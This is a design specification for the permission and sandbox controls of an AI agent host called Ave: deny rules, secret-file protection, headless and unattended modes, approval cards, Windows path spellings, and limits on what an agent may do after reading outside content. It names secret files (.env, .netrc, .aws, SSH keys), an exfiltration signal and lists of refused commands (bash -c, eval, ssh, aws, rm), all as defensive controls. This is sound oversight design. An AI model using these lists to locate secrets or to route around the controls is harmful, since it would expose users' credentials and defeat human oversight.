**Ave home sandbox read boundary (owner decision 2026-11-07).** The read deny covers the Ave home as one directory by default, including children added later. Inside the Ave home, a confined process can read only the children `src/permissions/ave-home-read-boundary.ts` lists and its own wrap grants: workspace, its own sandbox HOME and temp, its own plugin, agent plugin or MCP server directories, a marketplace server's own data directory, and the host runtime layout. Windows container staging is outside the Ave home. Grants elsewhere in the Ave home are withheld, and a plugin-chosen directory there is refused. `certs` and `sessions` stay on the protected floor and still need their own pierce. An Ave home or entry that cannot be safely resolved refuses confinement. The [platform mechanics](architecture.md#ave-home-boundary-and-protected-name-mechanics) specify the boundary checks.

**Container runtime root.** The runtime root is on the read floor. On every platform, the invocation's own allocated `HOME` and paths below it stay readable under the shell policy's private-root matcher. No saved rule of the person is about it, so a rule that covers it leaves it open. The shell policy refuses a working directory inside the runtime root. Windows establishes the root at sandbox start-up. If the root cannot be proved private, every container start is refused. On Linux a root removed while Ave runs is not created again: every container start is refused, and the user is told to restart Ave (owner decision 2026-12-11), because a running bubblewrap holder would read a re-created root. A private Windows root (the Ave home, its boundaries and the runtime root) has a protected DACL that grants full control to the user and SYSTEM and to no one else; SYSTEM lets the container build its process environment when a deny names a missing path. A user-only root from an earlier version gains the SYSTEM entry once, at the next boot or sandbox start-up. Windows sandbox HOMEs live under that root too, so an unproved root also makes every sandboxed process (shells, MCP servers, workers, extensions, the memory map) unavailable, with a named reason, until a restart or an install repair. See the [runtime root contract](../design/windows-extension-policy-contract.md#runtime-root) for placement and proof.

**Files the person closed (owner decisions 2027-01-01 and 2027-01-02).** A saved `Read(<path>)` or `Edit(<path>)` deny is collected once per
call or start, from the user's and the project's rules, by one function (`savedFileDenies` in `scoped-rule-matcher.ts`). The file tools judge
paths with it, and the composers of the isolation turn the same list into rows, so that both close the same files:

- A rule on a folder closes what lies in it. `*` and `?` stay within one name, `**` spans folders. `~`, brackets and braces are refused when
  the rule is saved, with the reason; so is, on Linux, a pattern with `**` that begins at the root of the disk.
- The isolation is wider in one point: what is closed for reading cannot be changed or moved there, since under another name it would be open.
  A closed file is known by its path, so the folders above it keep their place while a command runs: none can be moved, removed or replaced, from the
  file up to the write folder. They follow from the closed
  paths found when the command starts; on macOS each name in the write folders is asked of the rule itself, so the form of a rule does not matter. Folders
  without a closed file can be moved as ever. A folder that cannot be listed is held too. A refused move names the rule and the closed file.
  Not held: a folder in the shared temporary folders, which hold what all programs of this computer leave there, and a folder whose first closed file another
  program makes while the command runs. The file itself is closed there by its name.
  For a path that does not exist yet, the folders it names cannot be created. A file's name and size stay visible.
- The run's own `HOME` and temp folder and `/dev` are not the person's files and stay open under every rule. A rule on a folder above the
  system's program folders leaves those open; a rule on one of them, or inside one, holds. Programs installed elsewhere are closed by such a rule.
- On macOS a name in composed and in decomposed form is one file, as case is one. Beside one ASCII character `?` takes a run of other characters in
  the isolation, which is wider than in the file tools. The temporary file the system's shell writes for a here-document (`sh-thd-<number>` in the
  folder the command starts in) stays open: that shell takes no other folder for it, and without it `<<` fails in a closed project.
- macOS holds a pattern by name, so also for files that appear later. Linux holds real paths: a pattern is looked up when the command starts,
  and the result is kept as long as no folder it was read from has changed; then only the changed folders are listed again (macOS keeps the same look-up, for the folders above the files). A folder that cannot be listed is closed whole. A rule that needs
  more than 1,000 mounts, or ten seconds to look up, refuses the command and names a spelling that works; the settings say so when it is saved.
  On macOS, with more than 400 such folders, every folder inside the fullest entries of the write folder (often `node_modules`) keeps its place instead;
  after ten seconds, every folder of that write folder does.
- A refusal inside an isolated command names the rule when the output names the path.
- Extensions, their workers and MCP servers start with the closed files closed, by the rules of every known project. One fails to start, naming
  the rule, only when a rule closes its program or its whole folder. A rule saved while one runs holds from its next start. The rules of every
  registered project, and of each project that has rules of its own, are read before the first one starts with the app; rules that cannot be read stop the start.
- A read rule that closes the folder a command runs in (`Read(**)`, `Read(/**)`, `Read(/)`, `Read(/*)`, the project or a folder above it) refuses the command
  on Linux before it starts, and the message names the rule: that container has no closed folder to start in. On macOS the command runs with the folder closed.
- On Linux a link that only a pattern finds does not close its target, which stays as its own name has it. A rule that names the link closes the target.
  Names in another Unicode form than the rule spells them are closed on both systems, as by the file tools. On Linux such a name that a pattern gives after its
  first wildcard is found only in folders the command may write.
- Under a rule on a folder above them the run's own home and temporary folder stay usable, and of Ave's programs the files alone that hold the command.
- A refusal that names no closed file (`ln`, and `mv` on Linux) is followed by the closed files that the failed command itself names.
- A look-up ends after ten seconds. What was listed until then is kept, so the next command goes on from there. Until all is listed, macOS holds every folder in
  that write folder, and Linux does not run the command; macOS says once which folder and which rule took the time.
- The look-up is made once for a start and is no part of the decision, so files that come and go never void it. Reading the saved rules again moves the
  decision's epoch only when their content changed; a call refused for that names the part that did.
- What the person closed is a required part of every start of an isolated command and of every holder, so a new way to start one does not compile without it.
- On Linux a running extension keeps what was mounted at its start: a file that the host renames over a closed one is open to it until its next start.
- A command without isolation is refused when it names a file closed for reading, or writes one closed for changing. What its programs open is not held.
- Not held either: another name (hard link) that a file had before the rule or the command, a folder that a command makes itself and moves, a version stored in Git, and what the person opens or attaches.
- **Secret files with nobody there (owner decisions 2027-01-01 and 2027-01-02).** When nobody can answer for a command, its programs
  cannot read or change a secret file. Which files are secret, the list for Ave's own read tool decides, with two exceptions: `.npmrc`, and keys in a folder named for tests.
  So `.netrc` or a project's `.aws` folder count, and a `*.pem` or `*.key` only if it holds a private key. They cannot be deleted, moved, replaced or linked away, nor can a folder that
  holds one that is no `.env` file be moved. A new one can be made; on macOS nothing can be added to it in a second step. A file that holds only certificates is no secret. With more than 400 of them closed by their path on macOS, more than 1,000 files and folders on Linux, more than 400 files of any name on Windows, or a look-up over ten
  seconds, the command is refused with the reason. Secret files in the project and its write folders, apart from the shared temporary folders, are looked up when the command starts. macOS closes the names of `.env` files and of
  `id_rsa` and its siblings everywhere, so also for files that appear later; Linux and Windows close the files that the look-up finds.
  Known limits: a `*.pem` or `*.key` file elsewhere on the disk stays open, since programs need the certificates there; where Ave may not look into files, outside the
  projects it knows, and for a file over 1 MiB, such a name counts as a key; on Linux and Windows also any other secret file outside
  these folders that the read floor does not close, and one made after the start. Key files stay open in a project folder named for tests
  (`src/shared/test-folder-names.ts`), `.env` files do not. A command that names a secret file is refused before it starts, as before, `.npmrc` included. The result names the file
  a program was refused; if the output names none and the command failed, it names the `.env` files beside it. With a person there nothing changes.
- **Windows.** The file tools hold these rules, a command that names a closed file is refused, with isolation or without, and what an isolated command's
  programs open is held. So is what an extension or server opens: it starts with these files
  closed, and does not start when a rule closes its program, its start folder or a folder approved for it. With a saved pattern it is started with fewer
  places when their paths fill half of its start message. One that the person approved to run without isolation does not hold single files. The container closes real paths, so patterns are looked up when the command
  starts, in all folders it may read. A rule that names a path always holds, or the command is refused with the rule's name.
  The container holds places and no links: what a rule, a pattern or a secret file names through a link is closed at the link's target, and the link itself
  can still be replaced. Of a place that is not there yet the first missing folder is closed, so it cannot be made; a drive that is not connected holds nothing to close.
  A named place that cannot be looked at, as on a network drive or a share (`Read(//server/share/x)`), stops the command with the rule's name when it lies in one of the command's folders, and needs nothing elsewhere.
  Every container may read the folders of the system and its programs (`Windows`, `Program Files`). A file there is closed when a rule names it; a folder or a pattern there is not.
  At most 400 files and folders are closed for one command, since each makes its start slower. Secret files past that refuse the command, as above.
  What patterns find past it, or after ten seconds, stays open to the command's programs; Settings says so when the rule is saved.
  The rows are made once for a start, and the check before the command's release uses the same ones. The result names the closed files that the output of a
  failed command names, by Ave's own record of them: Windows reports a refusal in the language of the computer.
  On Windows a saved file deny holds for an isolated command at the path the rule names. It does not follow the file when a folder above it gets another name.
  To be sure, close the folder directly inside the project: it is then closed as a whole. The same goes for extensions and servers, also when another one
  that may write the folder gives that other name: two of them may use one folder with a closed file in it at the same time.

Unenforceable Windows deny: every Windows deny row is admitted to the object it names before any later lookup. A row that cannot
be admitted (a share, mapped drive or link to a remote target, a device, an unclassifiable reparse point, an incomplete walk, a
missing helper, a glob whose static base cannot carry the deny) is never dropped or withheld around: boot refuses confinement and
host shells take the same `sandbox-unavailable` floor (no-confinement floor above). The card names a network location only when every refused row is a
share, mapped drive or link to a remote target; otherwise it names a protected path that could not be resolved safely. A
per-command deny refused when one command is wrapped fails that command; it never runs unsandboxed or proxy-only.

### Device and share spellings

Windows device and share spellings. A device spelling (`\\.\X:`, `\\?\X:`) or a loopback administrative share (`\\localhost\X$`, `\\127.x.x.x\X$`, `\\::1\X$`, the host's own name, and their `\\?\UNC\` and `\\.\UNC\` forms) is mapped, without filesystem access, to the drive path it names. Because `X$` does not prove that identity, the spelling is judged on the union of the drive path's evidence and opaque evidence: the drive path's secret and admission matches apply (the Ave settings file is a secret read with the drive path's reason, a credential store is admission-denied), and the target also counts as an unknown protected target, so an ordinary file read through `\\localhost\X$` asks (headless: deny). This holds under a project root spelled through a loopback share too: that root names a local drive, so it is no share workspace. Project key material (`*.pem`, `id_*`) is matched by name through an alias, so its read is the drive path's secret read.

- Unmapped spellings. A share that names no local drive is ordinary project access only inside an authorized share workspace, whose root may be a share. Every other spelling that names no local drive cannot be shown to avoid a protected target: a remote share, GLOBALROOT, volume GUIDs, bare volume devices, the NT `\??\` prefix, a component ending in a dot or space, and a slash or empty component after `\\?\`. Each is never mapped, and any read or write of one takes the one-shot project-escape floor on every route and in every mode. No mode, reviewer, allow rule or remembered grant passes that floor, and headless denies. An Ave-home credential store reached only through such a spelling takes the same floor instead of the drive path's deny.
- Directory authority. Layer 1 keys a share or device operand, and a directory granted in such a spelling, by that spelling. A drive path's grant never admits its loopback spelling, and a loopback grant never admits the drive path.
- No network I/O. Stream suffixes (`::$DATA`, `:name:$TYPE`) are removed before matching. Before the walk opens a drive root, it reads the drive's MS-DOS device mapping through the path-kind helper, which opens no file. A drive mapped to a share is judged as that share, and nothing on it is opened. A drive mapped to a device or to nothing (absent) is judged opaque the same way, and so is one the helper cannot classify; each fails closed. A project on a mapped drive is therefore a share workspace. The walk also stops where a lookup returns a share or device physical parent. At a link whose target is a share or device spelling, loopback included, the walk stops, and the path is judged by the spelling the link reaches, never by the local spelling before it. Nothing past that link is opened or resolved, so a link inside the mapped drive path behind it is not followed. Native file tools therefore refuse a write reached only through a share or device spelling before any approval, including a write to a mapped drive. A PowerShell write or delete through a share or device spelling, a drive alias such as `\\?\X:` included, takes the same one-shot project-escape floor as `\\.\X:` and the loopback shares: an alias maps a read, never a write target. The shells keep an NT-prefixed operand as spelled. The native tools open it against the current drive and fold slashes after `\\?\`, so those spellings also carry the evidence of the path the tool opens. Session setup still reads a share workspace root itself, mapped drives included: whether it exists, the `.git` markers that locate project rules, and the root a reviewer replay binds to. Judging a target does not.
- Transfers. A PowerShell read through a drive alias gets the drive path's decision and reason, but only in a stage that can do nothing but read. A share spelling, loopback included, stays a UNC upload signal (high in the risk classifier) as a destination, a sink, or an operand of any other stage.
- Use-time identity changes are accepted under the same-user threat model. The identity checked at decision time can change before the tool opens the path, for example through a remapped drive or a swapped link. A process able to make that change already acts as the user, so no use-time re-check is added.

### Restorable writes

"Checkpoint available" is decided on each write target's realpath-native filesystem identity — `canonicalPath(resolve(path))`, the spelling the checkpoint recorder keys a mutation on — not the permission matching form, which lowercases the win32 drive letter and so made the pre-check disagree with the recorder on every Windows write. Win32 now matches POSIX: a leaf symlink or a dangling link cannot be snapshotted, so it asks; a write through an in-project directory junction/symlink is followed and auto-allows because the real target stays undoable; a junction/symlink that escapes the project roots is denied by the project-membership test (which uses the realpath'd form), not by the checkpoint gate. (win32 native-path parity, 2026-10-31.)

### Answers and working folders

An approval for a host process binds the physical working directory when the card is issued. The launch must still match that directory. The Windows trusted host launch binds the same physical working directory in both the approval and the exact trust receipt and rechecks it before spawn. Remembered shell choices in any offered scope require the execution directory to remain current. A conversation allow is keyed by the physical working directory, so another directory asks again. A host-terminal session waiver likewise requires the command's sealed directory to match before and after the audit wait. A project save also requires the same physical project root and marker. When a required identity changes before the write, the current owner receives the stale-scope notice and the exact card settles denied. The command needs a new request.

`personAnswerStands` owns pending-answer policy across tool, directory, hook, late, plugin effect and shell egress approvals. Each of these cards is opened with `openPendingAnswerCard`, which binds the call's current permission check to the card. The owner alone runs that check when the answer arrives, also when the policy did not move, so no caller can skip it; a check that has no result refuses the answer. An allow the person asks such a card to remember (a rule, an exact approval, the session waiver, the conversation allow) is checked when asked, held by the gate and written only after the answer stands; a stale or refused answer saves nothing, and a write that fails refuses the call. A deny rule is saved when asked, and only that authenticated save lets a non-memory policy step pass. A current denial takes precedence over the answer, including after a session waiver. `permissionQuestionOf` is the one definition of the question: floor, floor reason, the reason of a floorless forced ask, limited shell analysis, session eligibility, the floor behind it and the path details the card shows (protected entry, secret pattern). When the fresh check is a forced ask with another question, or a forced ask on an unforced card, the answer is stale. The audit keeps the person's Allow as `[approval:answer-stale]` with its outcome, `authority=none` and both questions. The main card, the hook, the surface fallback and the out-of-directory card refuse the call with "the question changed after you answered; run it again to see the new question". A late card's Allow is asked again on a new card. A stale Deny is reported as the person's Deny. None issues write authority. A standing Allow is handed on as a `StandingAnswer`, an object only the owner makes, bound to the card's request, its answer, the action and the question. The folder grant, the shell permit, the host policy authorization, terminal typing and the remembered allow each take that object and spend it once, and only on a use the card named when it was opened; a raw answer or a flag opens none of them. A plugin effect card is such a card too: its Allow resumes the effect, and leaves a once, session or always grant, only by spending its own standing answer. The terminal write authority seals the same question and refuses before typing when it changes. Sandbox-unavailable metadata (session eligibility, the floor behind it) is derived for the final floor only, so a promotion to other-principal drops it. Shell egress checks the current policy and destination before saving an edited network allow or using consent.

**Internal approval lifetime (owner decision 2026-11-02):** skill-load cards (MCP server skills) and hook-command cards bind the originating controller authority to the same session as ordinary tool cards. Revocation while waiting denies the answer and subsequent skill registration or hook spawn; internal cards cannot outlive authenticated authority. Skill-grant persistence also rechecks authority after queued/asynchronous preparation and immediately before its atomic commit; revocation during that wait records no grant.

### Launch admission

**Launch admission (outside this tree):** starting a confined process can be refused before any tool call reaches this tree. The refusals are a closed list: a backend that rejected the start or is not ready for it; a grant beyond the extension's own roots, its catalog, an approved-folder read grant, or its own approved stdio MCP write grant, or one that pierces the sensitive floor or reaches host-only storage; a state directory that is a link or that the process names itself; a restart after an exit that could not be verified; a grant of a volume root, or an admitted root under a denied path; a deny that cannot be resolved or applied; a launcher that is missing or not the pinned build; a proxy that is not loopback, a working directory outside the grants, or an incomplete environment; an Ave home that is a link or cannot be listed; an identity that changed. Each refusal names its cause. A refusal never substitutes another route. Not yet implemented: one stable reason code for every refusal.

## Notes for the decision tree

Conditions, mechanics and platform details behind the [decision tree](permission-decision-tree.md), moved here on 2027-01-01. Where a note and the tree give different answers, the tree decides. Dates are the owner decisions the notes came from; replaced sentences are in the [history](permission-decision-history.md). Codes: 질문† is "asks once" in the tree, W2 and W3 are commands and file edits with nobody there, and letters such as `K` or `UN` are the steps of the earlier diagram.

### Unknown effects, boundaries and judges (notes)

- Unavailable is a state, not an outcome. A confinement capability is ready, checking or unavailable (with a reason). A state never runs anything by itself and never silently substitutes another route. It resolves to contained on another proven route, to ask-human, or to deny, by the unknown rule:
- **U1, unknown effect** (a dynamic path, an unresolved working directory, an unknown destination class): ask. Being unknown never allows it; in Allow the mode may still answer the ask inside a container. On the host route, where the effect may be a 질문† target, the ask is raised to ask-human for PowerShell on the Windows host plan; other host shells ask an ordinary ask. Inside a container it stays an ordinary ask. The one deny: on the Windows container route an attended PowerShell command with a dynamic path is denied before the card (`contained-dynamic-path`), because the tool would refuse it after consent. An attended contained read whose path variables all resolve to literal, ordinary project paths skips that denial, if the launch carries a complete read-deny scan (owner decision 2026-12-23 for a folder that the read-deny scan denies as a whole: it is not walked and stays unreadable). Conditions: [details](#unknown-operands-in-powershell).
- **U2, unknown boundary** (confinement was requested but cannot be proven for this start): the [no-confinement floor](#the-no-confinement-floor-notes). An explicit per-server requirement for stdio MCP confinement stays pending while checking and refuses when that boundary cannot be proven. A human answer cannot waive the requirement.
- **U3, unknown judge** (owner decision 2026-11-24; the policy store is unreadable, a helper is silent, an identity probe failed or changed, evidence is missing): deny or refuse, with the fix named. No approval, session grant, rule, reviewer or mode waives it. One case is the boot category helper-unavailable (the privacy helper did not answer): host shells and host hooks are denied, and so is a confined shell whose home denies were skipped or could not be applied without that helper; no extension is offered a start without isolation; the notice tells the user to restart Ave. A capability that is still checking is pending, not an error.
- A budget (analysis size, fork count, time) may only turn an outcome into ask or refuse, never by itself into allow.

### Table rows (notes)

- **in-project write/edit/delete (checkpoint available)**: A reviewer allow still requires the checkpoint. Earlier rules and floors still apply. Nobody there: W3
- **sandboxed shell with an outstanding unproven or destructive signal**: Includes unreadable arguments and the 16-fork cd budget limit (owner decision 2026-11-25).
- **PowerShell analysis cannot check a saved PowerShell deny rule**: Refused at admission with `shell-analysis-limit`, before ask, allow or remembered rules are read. An earlier admission result or conclusive deny takes precedence.
- **shell command that reaches the analysis-limit floor**: One-time only: no session waiver, no rule pass. The card shows the full command and the unchecked-part notice.
- **PowerShell statement using provider-qualified variable notation**: `${X:…}` or `$X:…`, read or write, also the splat `@X:`. Unsupported structure on every route, refused before any card, naming the cmdlet form to use. Exempt are only `env`, `variable` and the scope modifiers `global`, `local`, `script`, `private`, `using` and `workflow`; a script that also changes a PSDrive refuses these too. New-PSDrive (ndr, mount) and alias definitions (Set-Alias, New-Alias, Import-Alias) are refused the same way. A standalone Remove-PSDrive (rdr) takes the protected-path floor; a name or input Ave cannot read takes the analysis-limit floor. Conditions: [forms](#powershell-variable-notation).
- **verified ordinary host read**: After admission, floors and rules: an attended host shell command whose native launch, local inputs and live binding are proven read-only; recorded as `verified-host-read`. Without the proof the ordinary mode decides. Git reads differ by platform: on Windows (owner decision 2026-12-07, "이 PR에서 검증 구축") the folder must be inside the project; on macOS and Linux, reads from linked checkouts keep the permission card. On the Windows Git Bash plan they pass the no-confinement floor only with verified Ave home privacy at boot. PowerShell git reads still ask. Conditions: [forms, installation proofs, drive and version](#verified-git-reads).
- **literal `pwd` or `echo` in the project root, or PowerShell `pwd`/`Get-Location`/`echo`/`Write-Output` on a pinned startup**: Attended here or over the owner's remote connection. On the Windows Git Bash plan only with verified Ave home privacy at boot. Every 질문† applies; of the no-confinement floor only that plan is passed. See "In-project read-only shells".
- **shell command allowed for this conversation (same text, dialect, physical cwd and route, on broker routes also the workload instance and guest cwd)**: See "The conversation allow". In memory only, no rule. Of the 질문† it passes only the no-confinement floor on the Windows Git Bash plan, with verified Ave home privacy at boot, and the other-principal floor (see "What was allowed for the conversation stays allowed").
- **host shell (sandbox off, or isolation turned off for this conversation on macOS and Linux) / explicit host request on a host whose backend is ready**: A saved host rule that exactly matches the command passes an ordinary explicit host request. The Windows Git Bash plan uses the no-confinement floor instead.
- **network / web fetch**: An attended fetch to an origin the agent browser was allowed for this conversation passes at `R`; so does an address of this computer that the user wrote, also with nobody there.
- **no-confinement floor for shell, host hook and agent terminal commands, including explicit host requests**: See [no-confinement floor](#the-no-confinement-floor-notes).
- **Windows, macOS or Linux extension start with optional confinement and no confinement backend, incl. a start whose backend readiness deadline expired**: owner decisions 2026-11-25 and 2026-11-27; see "Extension starts"
- **Independent local stdio MCP start with an explicit per-server route**: explicit on: contained with proven holder, pending while checking, otherwise refuse; explicit off: current exact local desktop owner choice and live owner check, otherwise deny (Default), same (Auto), same (Allow). After H and before the optional extension-start exceptions. No explicit host route for remote, headless or scheduled starts.
- **Independent Windows extension start blocked solely by the verified MXC staging or protected-name limitation, or by a proven platform incompatibility with optional isolation**: exact question to the owner, at the desktop or on a paired device of theirs, or valid trust receipt for the exact launch definition (Default), same (no reviewer) (Auto), same (Allow). Headless and scheduled starts and starts of any other remote origin deny; see "Windows trusted host extension starts"
- **explicit user ask rule**: Before mode, reviewer, allow rules, remembered approvals and tool kinds; after admission, deny rules and floors. Offers once, this conversation (same invocation, in memory) and deny. The rule itself changes only in Settings.
- **headless ordinary host shell**: owner decision 2026-12-07. Mode, reviewer, read-only proof and remembered grants do not answer it, except for the Git work the tree names. The notice names the cause and the way to run it attended. A forced floor still denies, except the saved project rule on the Windows Git Bash plan (exact or literal token prefix, live launch evidence). Routine turns and automated continuations use this row. A template stage, its descendants and a user-owned surface stay denied even with a saved rule. A bound remote controller counts by the same attendance checks.
- **headless (no human), anything that would ask**: The denial names its cause and what the user can do, one reason code per cause; "do not retry" appears only on the no-approver and unattended denials. No deferred approval: recently denied is history, and a rerun by the user is a new decision.
- **W2 headless contained Bash or PowerShell**: allow a proven read-only command that chat runs without a card (Default), also contain a command that passes the chat containment check without unproven or destructive effects (Auto), same (Allow). owner decision 2026-12-07. Admission, deny and ask rules and floors come first. Operands stay inside the approved project roots, in both spellings. Deny when confinement is unproven, a card would be needed, or an operand touches a secret, protected name, Ave home or outside path.
- **W3 headless `write_file`, `edit_file`, `multi_edit` or `apply_patch`**: allow with a matching saved project Edit rule or persistent project approval covering the exact target path set (Default), same (Auto), allow without a saved grant (owner decision 2026-12-24) (Allow). owner decision 2026-12-07. Admission, deny and ask rules and floors come first. Both spellings of every target stay inside approved project roots and clear of secrets, instruction files, protected names and Ave home (a stage's own workspace excepted). A link out denies. So does a turn with outside content or a file read in Default and Auto; not in Allow (owner answer 2027-01-01). Otherwise deny with `no-approver`. A checkpoint, automatic review and conversation approval supply no grant; persistent approvals are rechecked before the write.
- **unattended template stage (schedule-started run)**: inside the envelope and any required isolation profile: W2 for native shells, W3 for file edits; other eligible envelope calls allow, contain or review (deny only); everything else denies with "do not retry" (Default), same, with W2 using the chat mode (Auto), same, with W2 using the chat mode; W3 needs no saved grant for a file edit inside the envelope (owner decision 2026-12-24) (Allow). An all-read-only version has envelope-bound local reads only, plus the host run-failure report tool. The mode is the one at the time of the call. See "Unattended lane".

### Reading, helpers and runs without a person (notes)

- **Tainted project read (owner decision 2026-12-06):** in a turn that carries file-content taint, a built-in `read_file`, `grep_files`, `list_files` or `glob_files` call inside an approved project root takes the ordinary decision instead of the other-principal floor. Conditions: [reading and working after outside content](#after-outside-content-notes).
- **Editing outside the folder after a read (owner decision 2026-12-24):** (sentence in the tree) The floor stays, so the person answers this card and no reviewer does. It offers once and this conversation, never always, for creating or editing a file where the turn's own file reads are the only reason the card is forced. In a folder that is always allowed the answer covers that file; elsewhere it covers the folder. A deletion, a protected or a secret file keeps the card for once.
- **What was allowed for the conversation stays allowed (owner decision 2026-12-24):** "아니 이번세션에 허용으로 가는게 맞겠어. 승인요청을 위험회피나 전가 수단으로 쓰지마. 경험은 동일해야해." In one sentence (owner decision 2026-12-25): (sentence in the tree) A command counts as allowed only in its exact text. An isolated command that nobody allowed yet can be allowed for the conversation after file reads too, not after web or extension content.
- **Sub-agents of a conversation (owner decision 2026-12-24):** asked (sentence in the tree) answered "고치고". The conversation's answers about folders, files and commands hold for a sub-agent that such a turn started, for as long as they hold there; after web or extension content they still hold for its file writes. What the person answers for the conversation on the sub-agent's card is the conversation's answer; if that conversation is no longer open, it stays with the sub-agent. The sub-agent begins with the content that the turn that started or continued it held, and asks where that turn's own call would. After it only read files, it works and asks like the conversation's own turn after a read, isolated commands included, unless the turn that started or continued it held other content than its own file reads. Its card offers what the conversation's own card would. Helpers of another computer, a phone, a schedule or a template get none. What the calling turn held holds for them too, and every sub-agent takes over who started that turn, whether nobody can answer it, and whether no window showed its chat when it began, also when it works on after the run is over (`TurnStart.caller`).
  - No isolation (owner decision 2026-12-25): (sentence in the tree)
- **A new repository in Allow mode (owner decision 2026-12-24):** (sentence in the tree) A folder the same command removes first counts as one without a repository, and the ordinary Git work in the repository just made follows it.
- **Git work in Allow mode without a person (owner decision 2026-12-25):** "허용 모드의 평범한 git 작업과 새 저장소 만들기는 예외다." The exception is to the saved rule that the row "headless ordinary host shell" asks for. It holds for a command made only of the Git work that the tree's Git section lets pass, of Git reads that Ave's read checks accept (`git status`, `git diff`, `git log`), alone or in the same line, and of `cd`; any other command in it needs the saved rule.
- **Runs started on the command line with Allow (owner decision 2026-12-31):** (sentence in the tree) The run is the one turn that the owner starts on this computer with `--exec-approve=allow`; a stored Allow mode alone, a sub-agent, a routine, a template stage and a remote controller do not count. An isolated command gets the answer that Allow gives with a person there in a turn that read nothing; what would be a card there is refused. That answer stays after the turn read files, web pages or both, with one exception: after content from outside and a file read, a command that itself deletes or discards (`rm`, `rmdir`, `find -delete`, `git clean`, `truncate`, a recursive `chmod`) is refused. Writing over a project file (`>`, `cp`, `sed -i`, `Set-Content`) is an edit and still runs. The project's own programs (`npm test`) still run there.
  - Always refused, also where Allow with a person runs it: a command that a deny or ask rule names, or whose program such a rule cannot read; where a deny or ask rule for the shell exists, a command that hands shell text to another shell (`bash -c`, `sh -c`, `eval`, `npx -c`); a named path outside the project; a named secret or protected file; a command that works on a server (`gh`, `az`, `aws`, `kubectl`, `terraform`, `ssh`) unless it is a known read there, and a form that destroys on one (`dropdb`); a database client such as `psql`; publishing; every `git` command that is not known as local work, fetching or an ordinary push, also with a setting for that one command that may change what runs; a container program such as `docker`; and a command that no isolation holds. These are also found in loops, subshells, substitutions and the text a shell is given to run, and behind wrappers and package runners. Such a text that Ave cannot read is refused. The programs that change a server are a list of known names; for every other program the isolation and the refusal of new connections hold.
  - A path or program that the command hides is held by the isolation, as in a script file.
  - In PowerShell only the commands of "Project programs" and "Literal project transfer" below count, and programs called with literal words one behind the other (`git status; curl.exe -q …`), because its variables, blocks (`foreach { … }`, `& { … }`), pipes and redirects do not show their commands.
  - A connection such a command opens is refused unless a rule or an earlier grant already allows its destination, it is the repository's own server in everyday Git work, or it is an address of this computer that the prompt names. `web_fetch`, extension and MCP tools are not commands and run (owner answer 2027-01-01).
  - Files (owner decision 2026-12-31): (sentence in the tree) After such content `read_file`, `grep_files`, `list_files` and `glob_files` follow "Tainted project read", and `write_file`, `edit_file`, `multi_edit` and `apply_patch` run where the change can be restored, in the project and in the folders handed in with it. A folder search leaves protected files out. Deny and ask rules, outside, protected and secret targets, links that lead out, a turn that another agent's message started or joined, and a deletion, move or copy that cannot be restored are refused there; other deletions, moves and copies with the file tools count as an edit (owner answer 2027-01-01). Writing over a project file with these tools is an edit and runs, as for a command.
- **Owner away:** the card waits as the person's one setting for an unanswered card says. The default never closes it; after 1, 5 or 10 minutes it is denied with the no-approver message.
- **Memory:** what a turn with outside content may do with memory, and which notes enter prompts, is in [architecture.md](architecture.md#memory) (owner decisions 2026-12-21). It changes no permission decision.
- **Skill memory (owner decision 2026-11-27):** at a host-verified task or session completion, the live, default-on setting authorizes one tool-free review and atomic, ledgered activation only in Ave's managed store, for the verified skill and project, while the owner's attended authority is current. Headless and scheduled completions only stage for later owner review. It grants tools and user-file writes nothing.

### Shell, isolation and Git (notes)

- **Deleting a drive root (owner decisions 2027-01-01):** "드라이브루트삭제는 하네스수준에서 막읍시다", (sentence in the tree). Refused at the entry check, before every mode, rule, grant, reviewer and card: `/`, every drive letter and share, `/Volumes/<name>`, `/mnt/<name>`, `/media/<user>/<name>`, and everything directly in one (`D:\*`). A folder below a root stays ordinary.
- **Shell default (owner decision 2026-11-02):** the shell sandbox is on by default on every supported desktop platform; an explicit stored false stays false. Only active isolation counts as sandbox evidence. Turning it on without an available backend warns visibly and claims no confinement. Agent typing into the user's terminal follows the shared surface choice.
- **Conversation host route (owner decision 2026-12-03):** on macOS and Linux the person, by a gesture at the desktop or on a paired computer of their own (owner decision 2027-01-02), may turn isolation off for one conversation's command blocks. Its bash and powershell calls are then planned as host shells; every rule, mode, floor and denial keeps its order and meaning. The choice answers no card and passes no floor. It is in memory for that conversation only, never saved, never inherited by children, stage sessions, hooks or extensions, and ends with the conversation, with the pairing it was chosen over, or when Ave restarts. It is unavailable while the sandbox is forced on by the environment or Ave home trust is pending. The card and the command block name the route each command took.
- **In-project read-only shells and the conversation allow (owner decision 2026-12-07, "레퍼런스 수준"):** both need an attended turn at this computer or over the owner's remote connection (no other remote controller, no owner-away run), no deny or ask rule, no rule-analysis ask, no exfiltration signal, no secret read, no unproven path, no analysis limit and no manual rerun. No 질문† may apply except the no-confinement floor on the Windows Git Bash plan, and that only with verified Ave home privacy at boot, and, for a command already allowed for the conversation, the other-principal floor. On any other fallback from a requested sandbox to the host, `pwd` and `echo` get the forced card too, and it offers no conversation allow. A literal `pwd` or `echo` runs without a card when the input holds no outside content, its physical folder is inside the project and outside the Ave home (owner decision 2026-12-25: (sentence in the tree) That folder is `workspace` in the Ave home; the rest of the Ave home stays outside), and no shell startup variable is set; any expansion, redirection, assignment or compound asks. PowerShell needs a pinned startup. Conditions: [exact forms](#in-project-read-only-shells-and-the-conversation-allow).
- **The conversation allow:** an eligible shell card that has no session allow of its own offers "이번 대화 동안 허용 / Allow for this conversation". It covers the exact command text, dialect, physical folder and route. A command with an unresolved path or executed word, a project escape, a secret, a destructive or sensitive form, a forced one-shot card or a code-running builtin keeps the once-only card; one such part keeps a whole compound once-only. Stage sessions and other conversations do not inherit it. Conditions: [exact forms](#in-project-read-only-shells-and-the-conversation-allow).
- **File patterns (owner decision 2026-12-25):** (sentence in the tree) So the target of such a pattern is no unknown effect (U1). This covers Bash operands, a Bash loop over a pattern, and the path of a PowerShell cmdlet, but not a pattern in the folder part (`cat fak*/x`), a loop over folders (`for d in fak*; do cat "$d/x"; done`, answered as `cat fak*/x`), a command's output as an operand, or a redirect.
- **Deny rule and nested shells (owner decision 2026-12-25):** A deny rule for commands also judges the fixed text that a command gives to a nested shell with `-c` or in a here-document, or to `eval`. Ask and allow rules judge the command as it is written.
  - An unknown program is any literal program name or project path with literal arguments. Every argument that may hold a path, also after `=`, `:`, `,` or an option letter, must stay inside the project and off protected and secret files. An argument that names no path is text.
